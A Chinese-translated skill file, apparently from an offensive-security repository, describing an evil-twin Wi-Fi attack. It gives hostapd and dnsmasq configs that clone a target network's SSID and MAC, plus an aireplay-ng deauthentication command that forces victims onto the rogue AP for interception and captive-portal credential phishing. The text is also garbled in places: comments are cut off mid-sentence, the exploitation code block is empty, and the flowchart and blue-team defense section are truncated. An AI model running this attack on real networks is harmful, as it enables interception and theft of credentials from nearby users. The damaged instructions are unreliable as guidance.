---
name: rogue-access-point-evil-twin
title: 流氓接入点（邪恶双胞胎）
description: 部署一个邪恶双胞胎（流氓接入点）来克隆合法 Wi-Fi 网络的 SSID 与 MAC 地址。将此与有针对性的取消认证攻击相结合，攻击者可以强势迫使附近的受害者静默连接到恶意 AP，从而实现大范围的中间人（MitM）攻击、强制门户钓鱼与凭据拦截。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [wireless, evil-twin, rogue-ap, wpa2, penetration-testing, deauth, phishing]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/wireless/rogue-access-point-evil-twin/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# 流氓接入点（邪恶双胞胎）

## 使用场景
- 当开展物理红队行动或精确的无线渗透测试，以验证企业员工是否会连接到不受信任的网络时（例如验证访客网络隔离，或测试安全意识）。
- 当标准的被动嗅探（监听模式）只能获得加密的 WPA2/WPA3 数据包（这些需要离线破解），因而需要强势拦截无线网络流量时。
- 用于通过模仿目标组织真实登录页面的复杂强制门户钓鱼活动，直接从用户处收集企业凭据。


## 前置条件
- 支持监听模式与数据包注入的无线网卡（例如 Alfa AWUS036ACH）
- 安装了 aircrack-ng 套件的 Kali Linux 或类似发行版
- 物理上接近目标无线网络
- 获得测试目标无线基础设施的授权

## 工作流程

### 阶段 1：侦察（准备）

```bash
# 概念：要克隆一个网络 1. 启动网卡 airmon-ng start wlan1

# 2. 嗅探 airodump-ng wlan1mon

# 目标 BSSID: 00:11:22:33:44:55
# 目标 SSID: "Corporate_Private"
# 目标信道: 6
```

### 阶段 2：构建邪恶双胞胎

```bash
# 概念：我们必须 1. 配置 Hostapd # cat <<EOF > hostapd.conf
interface=wlan1mon
ssid=Corporate_Private
bssid=00:11:22:33:44:55
hw_mode=g
channel=6
EOF

# 2. 配置 # cat <<EOF > dnsmasq.conf
interface=wlan1mon
dhcp-range=192.168.1.10,192.168.1.100,8h
dhcp-option=3,192.168.1.1
dhcp-option=6,192.168.1.1
server=8.8.8.8
log-queries
log-dhcp
EOF

# 3. 启动 hostapd hostapd.conf &
dnsmasq -C dnsmasq.conf -d &
```

### 阶段 3：强制迁移（取消认证）

```bash
# 发送 aireplay-ng --deauth 100 -a 00:11:22:33:44:55 -c [VICTIM_MAC] wlan2mon
```

### 阶段 4：利用（强制门户 / MitM）

```bash
# ```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Setup ] --> B[Host ]
    B --> C{Does ]}
    C -->|Yes| D[Capture ]
    C -->|No| E[Increase ]
    D --> F[Maintain ]
```

## 🔵 蓝队检测与防御
- **无线入侵防御系统（WIPS）**：**802.1X / 企业级安全**：**客户端意识**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
流氓接入点（邪恶双胞胎）— 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Wifiphisher：[The Rogue Access Point Framework](https://github.com/wifiphisher/wifiphisher)
- Aircrack-ng 文档：[Aireplay-ng Deauthentication](https://www.aircrack-ng.org/doku.php?id=deauthentication)
- DEF CON 25：[Advanced WiFi Attacks](https://www.youtube.com/watch?v=kYJjRk67bF8)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/wireless/rogue-access-point-evil-twin/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
